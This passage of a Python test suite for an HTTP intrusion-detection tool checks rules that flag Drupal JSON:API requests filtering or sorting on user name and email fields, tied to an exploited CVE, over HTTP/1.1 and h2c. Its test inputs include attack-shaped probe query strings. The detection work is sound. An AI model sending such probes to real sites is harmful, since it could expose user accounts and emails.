          "HTTP-133" in codes(out))


def _d7_h2(target, peer=("198.51.100.5", "203.0.113.5", 80)):
    """Drive a real HEADERS frame through H2ConnectionState, as Y3 does."""
    st = hw.H2ConnectionState("d7h2", synced=True, peer=peer)
    blk = b"".join(_hpack_literal(n, v) for n, v in [
        (b":method", b"GET"), (b":path", target), (b":scheme", b"http"),
        (b":authority", b"drupal.lab")])
    return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                               hw.FLAG_END_HEADERS, 1, blk)],
                   from_client=True, now=1.0)


def test_d7_over_h2c():
    # The filter/sort path rides :path, so the h2c leg is the same rule
    # reading the same bytes.
    fire = _d7_h2(b"/jsonapi/node/a?filter[uid.target_id.entity.name]=x")
    check("D7 h2c: fires over h2c", "HTTP-133" in codes(fire))
    crit = _d7_h2(b"/jsonapi/node/a?sort=uid.target_id.entity.mail")
    f = _only(crit, "HTTP-133")
    check("D7 h2c: the severity annotation works over h2c too",
          f and f[0].severity == hw.CRITICAL)
    check("D7 h2c: the transport is recorded",
          f and f[0].evidence["transport"] == "h2c")
    quiet = _d7_h2(b"/jsonapi/node/a?filter[uid.target_id]=5")
    check("D7 h2c: the legitimate path is silent over h2c",
          "HTTP-133" not in codes(quiet))
    off = _d7_h2(b"/node/a?filter[uid.target_id.entity.name]=x")
    check("D7 h2c: the base-path gate holds over h2c",
          "HTTP-133" not in codes(off))


def test_d7_survives_dedup():
    # D7 is attack-class AND severity-split: a Critical must not be lost
    # behind a High already counted for the same client/server pair.
    w = hw.HttpWatch()
    high = b"GET /jsonapi/n?filter[uid.target_id.entity.name]=x HTTP/1.1\r\nHost: d\r\n\r\n"
    crit = b"GET /jsonapi/n?sort=uid.target_id.entity.mail HTTP/1.1\r\nHost: d\r\n\r\n"
    f1 = w.feed("p1", "10.0.0.1", "10.0.0.2", 80, high, True, now=1.0)
    check("D7 dedup: the High fires", "HTTP-133" in codes(f1))
    f2 = w.feed("p2", "10.0.0.1", "10.0.0.2", 80, high, True, now=2.0)
    check("D7 dedup: a repeated High is rate-limited",
          "HTTP-133" not in codes(f2))
    f3 = w.feed("p3", "10.0.0.1", "10.0.0.2", 80, crit, True, now=3.0)
    check("D7 dedup: the Critical still gets through",
          "HTTP-133" in codes(f3)
          and _only(f3, "HTTP-133")[0].severity == hw.CRITICAL)


def test_d8_meta_omitted_grammar():
    import json as _j
    yes = _j.dumps({"data": [], "meta": {"omitted": {"links": {}}}}).encode()
    check("D8 grammar: top-level meta.omitted", hw.jsonapi_meta_omitted(yes))
    for body in (_j.dumps({"data": [], "meta": {"count": 1}}).encode(),
                 _j.dumps({"data": []}).encode(),
                 _j.dumps({"data": [{"meta": {"omitted": {}}}]}).encode(),
                 _j.dumps([{"meta": {"omitted": {}}}]).encode(),
                 b'{"data":[],"meta":{"omitted"',
                 b"<html>meta omitted</html>",
                 b""):
        check("D8 grammar: not a top-level omitted",
              not hw.jsonapi_meta_omitted(body))
    # the cap is a stated blind spot, not a silent one
    big = b'{"data":[],"meta":{"omitted":{}}}' + b" " * hw.JSONAPI_META_SCAN_MAX
    check("D8 grammar: a document past the scan cap is not claimed",
          not hw.jsonapi_meta_omitted(big))


def test_d8_over_http():
    import json as _j
    w = hw.HttpWatch()
    body = _j.dumps({"data": [], "meta": {"omitted": {"links": {}}}}).encode()
    out = _d_resp(w, 200, [(b"Content-Type", b"application/vnd.api+json")],
                  body, path=b"/jsonapi/node/article", fid="d8a")
    f = _only(out, "HTTP-134")
    check("D8 http: fires", len(f) == 1)
    check("D8 http: warn posture", f and f[0].severity == hw.WARN)
    check("D8 http: carries no CVE claim",
          not hw.FINDING_REGISTRY["HTTP-134"].cves)
    check("D8 http: says unpatched OR debug, never a verdict",
          f and "either running JSON:API from before" in f[0].evidence["note"])
    # a patched site without the member
    w2 = hw.HttpWatch()
    out2 = _d_resp(w2, 200, [(b"Content-Type", b"application/vnd.api+json")],
                   _j.dumps({"data": [], "meta": {"count": 0}}).encode(),
                   path=b"/jsonapi/node/article", fid="d8b")
    check("D8 http: silent without the omitted member",
          "HTTP-134" not in codes(out2))
    # the media type gates it
    w3 = hw.HttpWatch()
    out3 = _d_resp(w3, 200, [(b"Content-Type", b"application/json")],
                   body, path=b"/jsonapi/node/article", fid="d8c")
    check("D8 http: a plain JSON content-type is not JSON:API",
          "HTTP-134" not in codes(out3))


def test_d8_is_server_scoped():
    import json as _j
    body = _j.dumps({"data": [], "meta": {"omitted": {}}}).encode()
    w = hw.HttpWatch()
    one = _d_resp(w, 200, [(b"Content-Type", b"application/vnd.api+json")],
                  body, path=b"/jsonapi/a", fid="d8d", now=1.0)
    check("D8 dedup: the first fires", "HTTP-134" in codes(one))
    two = _d_resp(w, 200, [(b"Content-Type", b"application/vnd.api+json")],
                  body, path=b"/jsonapi/b", fid="d8e", now=2.0)
    check("D8 dedup: a second path on the same server is suppressed",
          "HTTP-134" not in codes(two))


def test_d78_registry_and_catalog():
    d7 = hw.FINDING_REGISTRY["HTTP-133"]
    d8 = hw.FINDING_REGISTRY["HTTP-134"]
    check("D7 registry: tier F, high, shape",
          d7.tier == "F" and d7.severity == hw.HIGH
          and d7.confidence == hw.SHAPE)
    check("D7 registry: carries the CVE",
          d7.cves == ("CVE-2026-154269",))
    check("D8 registry: tier F, warn, posture",
          d8.tier == "F" and d8.severity == hw.WARN
          and d8.confidence == hw.POSTURE)
    c = hw.CVE_CATALOG["CVE-2026-154269"]
    check("CVE-2026-154269: recorded as explicitly unscored",
          c["score"] is None and c["score_unpublished"] is True
          and c["vector"] is None)
    check("CVE-2026-154269: carries Drupal's own rating",
          c["drupal_rating"] == "17/25")
    check("CVE-2026-154269: names the admission basis",
          c["bar_basis"] == "vendor_critical_exploited")
    check("CVE-2026-154269: not in KEV, decided",
          c["kev"] is False)
    check("CVE-2026-154269: the note records exploitation in the wild",
          "EXPLOITED IN THE WILD" in c["note"])
    check("CVE-2026-154269: the note names all four fixed releases",
          all(v in c["note"]
              for v in ("10.6.24", "11.4.15", "11.5.1", "12.0.1")))
    check("CVE-2026-154269: the note records the live KEV read",
          "catalogVersion 2026.12.16" in c["note"])
    check("CVE-2026-154269: the note refuses to guess the exploited leg",
          "is NOT published" in c["note"])
    check("CVE-2026-154269: the note records no PoC was sought",
          "none was sought" in c["note"])


if __name__ == "__main__":
    sys.exit(main())
